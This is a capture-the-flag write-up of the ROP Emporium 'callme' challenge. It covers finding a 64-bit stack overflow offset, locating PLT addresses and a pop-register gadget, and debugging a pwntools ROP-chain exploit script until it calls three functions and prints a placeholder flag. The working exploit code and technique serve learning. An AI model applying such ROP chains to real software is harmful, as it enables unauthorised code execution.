# callme

The goal is clear. Call the following in order with identical parameters:

```txt
callme_one(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d);
callme_two(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d);
callme_three(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d);
```

There is also a cryptic hint at the top of the
[challenge description](https://ropemporium.com/challenge/callme.html):

> If you keep using the call instructions already present in the binary your
> chains will eventually fail, especially when exploiting 32 bit binaries.
> Consider why this might be the case.

It's been a minute since I've written `x86_32` shellcode, but I think function
parameters are passed on the stack. That does should fragile. In the `x86_64`
case, I don't know what pitfall he is alluding to. Perhaps the takeaway is to
inject the `.got.plt` addresses after they are resolved rather than addresses of
`call callme_one@plt`, etc?

## Early Missteps

Even though we know that the initial offset is 40, I wanted to verify that
empirically.

### Non-Canonical Addresses - :foot: :gun: #1

Recall this technique from the instructions for
[ret2win](https://ropemporium.com/challenge/ret2win.html):

> For a quick and dirty confirmation of how many bytes are needed to cause an
> overflow in the 64 bit binary you can use `$ sudo dmesg -C` to clear the
> kernel ring buffer, run the program and type 40 characters followed by 5
> capital X's (why let the A's have all the fun) then type `$ dmesg -t` to see
> output that hopefully looks similar to the sample below:
>
> ret2win[14987]: segfault at a5858585858 ip 00000a5858585858 sp 00007ffe8c93d4e0 error 14 in libc-2.24.so[7fef0e075000+195000]

I misconstrued this as a quick and dirty method for *finding* offsets; in
reality it only provides *confirmation* that you've found the right offset.

```sh
$ sudo dmesg -C
$ ./callme
callme by ROP Emporium
x86_64

Hope you read the instructions...

> AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDDDDDDXXXXXXXXXX
Thank you!
Segmentation fault (core dumped)
$ sudo dmesg -t
traps: callme[7199] general protection fault ip:4008f1 sp:7fff86eb21b8 error:0 in callme[400000+1000]
```

I thought to myself, "let's pretend we don't already know the offset is 40" and
fed the program 10 bytes of "X" (0x58). To my horror, the kernel ring buffer
(accessed via the `dmesg` command) reported a general protection fault and did
not report my "XXX..." (0x585858...) in the instruction pointer or stack
pointer. Thus, I caused a crash without creating artifacts to pinpoint where it
happened.

The problem is that not all of the 64-bit address space is actually addressable
by the Operating System. The non-canonical address `0x5858585858585858`
triggered a general protection fault rather than a segfault. Overwriting the
high order two bytes produced an impossible address that faulted *before* the
CPU could attempt to jump to it.

Since the most significant two bytes aren't fair game for arbitrary values, we
can only use the `dmesg` trick to verify offsets (by just overwriting the low
order 5 or 6 bytes of the address) but not determine the offset with an
arbitrarily large overwrite. OS Paging schemes vary, but 48-bit addresses where
the high order 16 bits are are `0x0000` are common for 64-bit userspace Linux.

See also [mm.rst](https://elixir.bootlin.com/linux/v7.3.4/source/Documentation/arch/x86/x86_64/mm.rst)
in the kernel source documentation.

### Neglecting `pwn cyclic` Flags - :foot: :gun: #2

The CLI tools in [PwnTools](https://docs.pwntools.com/en/latest/commandline.html)
include `pwn cyclic` to generate [De Bruijn](https://en.wikipedia.org/wiki/De_Bruijn_sequence)
sequences that one can feed into buffer overflows and then calculate offsets
based on the sequence of bytes that overwrote the return pointer. This is its
help text:

```sh
$ pwn cyclic -h
usage: pwn cyclic [-h] [-a alphabet] [-n length] [-c context] [-l lookup_value | count]

Cyclic pattern creator/finder

positional arguments:
  count                 Number of characters to print

options:
  -h, --help            show this help message and exit
  -a, --alphabet alphabet
                        The alphabet to use in the cyclic pattern (defaults to all lower case letters)
  -n, --length length   Size of the unique subsequences (defaults to 4).
  -c, --context context
                        The os/architecture/endianness/bits the shellcode will run in (default: linux/i386),
                        choose from: ['16', '32', '64', 'baremetal', 'freebsd', 'windows', 'android', 'darwin',
                        'linux', 'cgc', 'powerpc64', 'aarch64', 'powerpc', 'riscv32', 'riscv64', 'sparc64',
                        'mips64', 'msp430', 'alpha', 'amd64', 'sparc', 'thumb', 'cris', 'i386', 'ia64', 'm68k',
                        'mips', 's390', 'none', 'avr', 'arm', 'vax', 'little', 'big', 'be', 'eb', 'le', 'el']
  -l, -o, --offset, --lookup lookup_value
                        Do a lookup instead printing the alphabet
```

Based on past experience or whatever tutorial I most recently Googled, I tried
finding the offset like this:

1. Generate a De Bruijn sequence using the default alphabet.

   ```sh
   $ pwn cyclic 70
   aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaara
   ```

2. Run the program through `gdb` and paste in the sequence to the prompt. (The
`-q` flag makes `gdb` quieter.)

   ```sh
   $ gdb -q ./callme
   Reading symbols from ./callme...

   This GDB supports auto-downloading debuginfo from the following URLs:
     <https://debuginfod.elfutils.org>
   Enable debuginfod for this session? (y or [n]) n
   Debuginfod has been disabled.
   To make this setting permanent, add 'set debuginfod enabled off' to .gdbinit.
   (No debugging symbols found in ./callme)
   (gdb) r
   Starting program: /home/------/rop_emporium_all_challenges/03_callme/callme
   [Thread debugging using libthread_db enabled]
   Using host libthread_db library "/nix/store/754mnxiiif3q5jm5qvczm0a0d50bp9zf-glibc-2.44-57/lib/libthread_db.so.1".
   callme by ROP Emporium
   x86_64

   Hope you read the instructions...

   > aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaara
   Thank you!

   Program received signal SIGSEGV, Segmentation fault.
   0x00000000004008f1 in pwnme ()
   (gdb) bt
   #0  0x00000000004008f1 in pwnme ()
   #1  0x6161616c6161616b in ?? ()
   #2  0x6161616e6161616d in ?? ()
   #3  0x616161706161616f in ?? ()
   #4  0x000a617261616171 in ?? ()
   #5  0x00007fffffffb6a8 in ?? ()
   #6  0x00000001f7fc0000 in ?? ()
   #7  0x0000000000400847 in frame_dummy ()
   Backtrace stopped: Cannot access memory at address 0x6161616a61616171
   (gdb) exit
   A debugging session is active.

            Inferior 1 [process 17083] will be killed.

   Quit anyway? (y or n) y
   ```

   Inspecting the backtrace (`bt` is the short hand) tells us that the memory
   address `0x6161616a61616171` is inaccessible. This is much more helpful than
   the general protection fault that `dmesg` would have logged for trying to
   jump to a non-canonical memory address.

3. Perform a lookup by passing the `-l <address>` flag to `pwn cyclic`.

   ```sh
   $ pwn cyclic -l 0x6161616a61616171
   64
   ```

At this point I mistakenly believed that the challenge description was wrong --
or that `callme` was an exception to the rule. Here I had proof the offset was
64, not 40.

Ultimately, dirty rotten cheater than I am, I asked AI about the offset and
learned where I had gone astray. By default, `pwn cyclic` generates unique 4
byte sequences. This is what you want for 32-bit architectures, but this is a
64-bit challenge. When I repeated the process with `pwn cyclic 70 -n 8` (which
generated a different 70 byte sequence) and performed the lookup with
`pwn cyclic -l 0x6161616161616166 -n 8`, lo and behold, the true offset was 40.

## Addresses Everywhere

The tools `rabin2` (it ships with `radare2`) and `objdump` give us an abundance
of function addresses:

```sh
$ rabin2 -i callme
nth vaddr      bind   type   lib name
―――――――――――――――――――――――――――――――――――――
1   0x004006d0 GLOBAL FUNC       puts
2   0x004006e0 GLOBAL FUNC       printf
3   0x004006f0 GLOBAL FUNC       callme_three
4   0x00400700 GLOBAL FUNC       memset
5   0x00400710 GLOBAL FUNC       read
6   ---------- GLOBAL FUNC       __libc_start_main
7   0x00400720 GLOBAL FUNC       callme_one
8   ---------- WEAK   NOTYPE     __gmon_start__
9   0x00400730 GLOBAL FUNC       setvbuf
10  0x00400740 GLOBAL FUNC       callme_two
11  0x00400750 GLOBAL FUNC       exit
```

```sh
$ rabin2 -R callme
HINT: Relocs not applied, some references may not resolve: use -e bin.relocs.apply=true
vaddr      paddr      type   ntype name
―――――――――――――――――――――――――――――――――――――――
0x00600ff0 0x00000ff0 SET_64 6     __libc_start_main
0x00600ff8 0x00000ff8 SET_64 6     __gmon_start__
0x00601018 0x00001018 SET_64 7     puts
0x00601020 0x00001020 SET_64 7     printf
0x00601028 0x00001028 SET_64 7     callme_three
0x00601030 0x00001030 SET_64 7     memset
0x00601038 0x00001038 SET_64 7     read
0x00601040 0x00001040 SET_64 7     callme_one
0x00601048 0x00001048 SET_64 7     setvbuf
0x00601050 0x00001050 SET_64 7     callme_two
0x00601058 0x00001058 SET_64 7     exit
0x00601070 0x00601070 ADD_64 5     stdout
```

Which addresses do we want? According to `man rabin2`:

- `-i` Imports (symbols imported from libraries)

- `-R` Relocations

Maybe we want the relocations, because they will have already populated at the
point we exploit the vulnerable function?

Or perhaps we want to re-use the calls in `usefulFunction()`.

```sh
$ objdump -d callme | less

00000000004008f2 <usefulFunction>:
  4008f2:       55                      push   %rbp
  4008f3:       48 89 e5                mov    %rsp,%rbp
  4008f6:       ba 06 00 00 00          mov    $0x6,%edx
  4008fb:       be 05 00 00 00          mov    $0x5,%esi
  400900:       bf 04 00 00 00          mov    $0x4,%edi
  400905:       e8 e6 fd ff ff          call   4006f0 <callme_three@plt>
  40090a:       ba 06 00 00 00          mov    $0x6,%edx
  40090f:       be 05 00 00 00          mov    $0x5,%esi
  400914:       bf 04 00 00 00          mov    $0x4,%edi
  400919:       e8 22 fe ff ff          call   400740 <callme_two@plt>
  40091e:       ba 06 00 00 00          mov    $0x6,%edx
  400923:       be 05 00 00 00          mov    $0x5,%esi
  400928:       bf 04 00 00 00          mov    $0x4,%edi
  40092d:       e8 ee fd ff ff          call   400720 <callme_one@plt>
  400932:       bf 01 00 00 00          mov    $0x1,%edi
  400937:       e8 14 fe ff ff          call   400750 <exit@plt>

000000000040093c <usefulGadgets>:
  40093c:       5f                      pop    %rdi
  40093d:       5e                      pop    %rsi
  40093e:       5a                      pop    %rdx
  40093f:       c3                      ret
```

Do we want the function's addresses or addresses of instructions that call them?

Recall the hint from the challenge description:

> If you keep using the call instructions already present in the binary your
> chains will eventually fail.

That will tentatively eliminate the call instructions in `usefulFunction`. If
the exploit fails, we can circle back and try them.

I also had a muddled view of the **import** vs. **relocation** addresses we
obtained from `rabin2`. My prior understanding of the GOT/PLT (Global Offset
Table and Procedure Linkage Table) was that the `.plt` is an executable, non-
writable section that jumps to addresses in the `.got.plt`. Assuming lazy
linking, the dynamic linker `ld.so` resolves symbols (a slow process) when they
are first encountered, but then patches the `.got.plt` with their actual
addresses in shared objects. So far so good? But I don't know how the imports
and relocations reported by `rabin2` interact with the GOT/PLT scheme, so I
asked an LLM. It sounds like the imports are the addresses of `.plt` stubs and
the relocations are `.got.plt` addresses.

Consequently, my best guess is that **we want to use the import addresses in our
ROP chain** because `.got.plt` relocation addresses will get overwritten by the
dynamic linker. We're standing on shaky ground, but let's give it a shot.

## The Remaining Pieces

### Babes, D00ds, and Their F00d

I didn't find a way to search for non-ASCII byte patterns with `ropper` or
`rabin2`, but a Google search suggested
`grep -obUaP "\x48\x89\xe5\x48\x83\xec" ./my_binary`.

I tried to find CAFEBABE, but it doesn't appear to exist in the binary in Big
or Little Endian form:

```sh
$ grep -obUaP "\xca\xfe\xba\xbe" ./callme
$ grep -obUaP "\xbe\xba\xfe\xca" ./callme
$ echo $?
1
```

According to `man grep`, the exit code of 1 indicates "not found" rather than an
error.

My next working assumption is that the arguments to `callme_one()`, etc. will
need to be hardcoded into the ROP chain.

### Gadgets in Plain Sight

This challenge is so beginner friendly that I didn't even need `ropper` to find
gadgets. The call to `objdump -d callme | less` I used to disassemble
`usefulFunction` also gave me `usefulGadget` as a bonus.

```txt
000000000040093c <usefulGadgets>:
  40093c:       5f                      pop    %rdi
  40093d:       5e                      pop    %rsi
  40093e:       5a                      pop    %rdx
  40093f:       c3                      ret
```

These are the exact gadgets we need to pass arbitrary arguments to functions in
accordance with the System V ABI for AMD64. The lone `ret` is also handy in case
we need to align the stack.

## Chain 1

Here is my first attempt at writing an exploit with the following assumptions:

1. Use the function addresses found with `rabin2 -i`.
2. Hardcode `D00DF00DD00DF00D`, etc. into the chain; it isn't in the binary.
3. Don't assume the stack is misaligned, but add `ret` later if you need it.

```python3
from pwn import *

BINARY = "./callme"

context.binary = BINARY
context.log_level = "info"

OFFSET = 40

# rabin -i addresses
CALLME1 = 0x00400720
CALLME2 = 0x00400740
CALLME3 = 0x004006f0

POP_RDI = 0x40093c
POP_RSI = 0x40093d
POP_RDX = 0x40093e
RET = 0x40093f

ARG1 = 0xdeadbeefdeadbeef
ARG2 = 0xcafebabecafebabe
ARG3 = 0xd00df00dd00df00d

payload = b"A" * OFFSET
payload += p64(POP_RDI) + p64(ARG1) + p64(POP_RSI) + p64(ARG2) + p64(POP_RDX) + p64(ARG3) + p64(CALLME1) + p64(CALLME2) + p64(CALLME3)

log.info("payload length = %d", len(payload))

io = process(BINARY)
io.sendafter(b"> ", payload)
io.interactive()
```

In theory, this ROP chain will:

1. Pop DEADBEEFDEADBEEF into RDI as the first function argument.
2. Pop CAFEBABECAFEBABE into RSI as the second function argument.
3. Pop D00DF00DD00DF00D into RDX as the third function argument.
4. Call `callme_one()`.
5. Call `callme_two()` with the same arguments.
6. Call `callme_three()` with the same arguments.
7. WIN!

In practice, this ROP chain:

```sh
$ python3 exploit1.py
[*] '/home/------/rop_emporium_all_challenges/03_callme/callme'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
[*] payload length = 112
[+] Starting local process './callme': pid 38658
[*] Switching to interactive mode
[*] Process './callme' stopped with exit code 1 (pid 38658)
Thank you!
Incorrect parameters
[*] Got EOF while reading in interactive
$ exit
[*] Got EOF while sending in interactive
```

The exploit script constructed a minimalist payload of 112 bytes. The exploited
binary politely informed us that we fed it incorrect parameters. The other
important clue is that it did not crash, so our stack is probably aligned.

## Revised Chains

### Fail Fast, Fail Cheap

Even though we have evidence to believe the stack is aligned, I added a `ret`
before `callme_one()` simply because it's the easiest thing to try.

Adding `ret` increased the payload size to 120 bytes, but the exit code of 1
was the same and again no crash. Also no flag.

### Pay Closer Attention to the ABI

Next we look for causes that are non-trivial to correct. Did I make a bad
assumption that RDI, RSI, and RDX would be preserved across function calls? Yes.

If we revisit `Figure 3.4: Register Usage` on page 23 of the ABI document
(previously cited in my writeup on the `split` challenge), none of those are
callee-saved registers. This will make our chain substantially longer.

When I popped the three arguments into place before each of the `callme_xxx()`
calls, the payload increased to 208 bytes. Alas, still no flag. The exit code
was still 1 and there was still no segfault.

At this point, blindly throwing a payload that *seems* correct does not cut it.
We need `gdb` integration to inspect what is really going on under the hood.

### GDB to Escape My Deadly Tunnel Vision

The observant reader may already have spotted the flaw in my ROP chain, `Chain
1`, above. It *seemed* right to me, but I remained stuck for a long while.

Getting GDB debugging to work with PwnTools in my Nix Flakes environment was
messy and I outsourced that bit to AI, which provided these lines in
`exploit.py`:

```python3
context.terminal = ["tmux", "splitw", "-h"]

gdbscript = """
    break *0x4008f1
    continue
"""

io = gdb.debug(BINARY, gdbscript=gdbscript)
```

For reasons presumably related to the Nix environment, I never got debugging to
work directly in my `Terminator` terminal. Fortunately, invoking `tmux` from
within `Terminator` allowed for `gdb` debugging with the program's output on the
left and a `gdb` terminal on the right.

The initial behavior I witnessed was `0xdeadbeefdeadbeef` would pop into `rdi`
where I wanted it, but then a gadget address would end up in `rsi`. Oddly the
gadget's execution would seem to partially recover with `0xd00df00dd00df00d` in
`rdx`. Over and over I entered the commands `disassemble pwnme`,
`next instruction`, `info registers`, and "examine 8 giant (i.e. 64-bit words)
in hex starting at `rsp`:

```gdb
(gdb) disass pwnme
(gdb) ni
(gdb) i r
(gdb) x/8gx $rsp
```

I tried reordering and even duplicating the `0xcafebabecafebabe` argument in the
chain, but eventually it dawned on me: `usefulGadgets` was not a collection of
three gadgets, each ending in `ret`; it was one big gadget that popped all three
function parameters into place.

When I restructured the ROP chain to call `pop rdi` (which included `pop rsi`
and `pop rdx` before returning) with arguments one, two, and three following, it
worked.

The last big of output looked like this:

```sh
Thank you!
callme_one() called correctly
callme_two() called correctly
ROPE{a_placeholder_32byte_flag!}

Child exited with status 0
[*] Got EOF while reading in interactive
$
```

Like the other challenges, the flag was just a placeholder, but it felt more
satisfying that you couldn't see it with just `cat`. Manipulating the `./callme`
executable with ROP was essential to decrypt it.
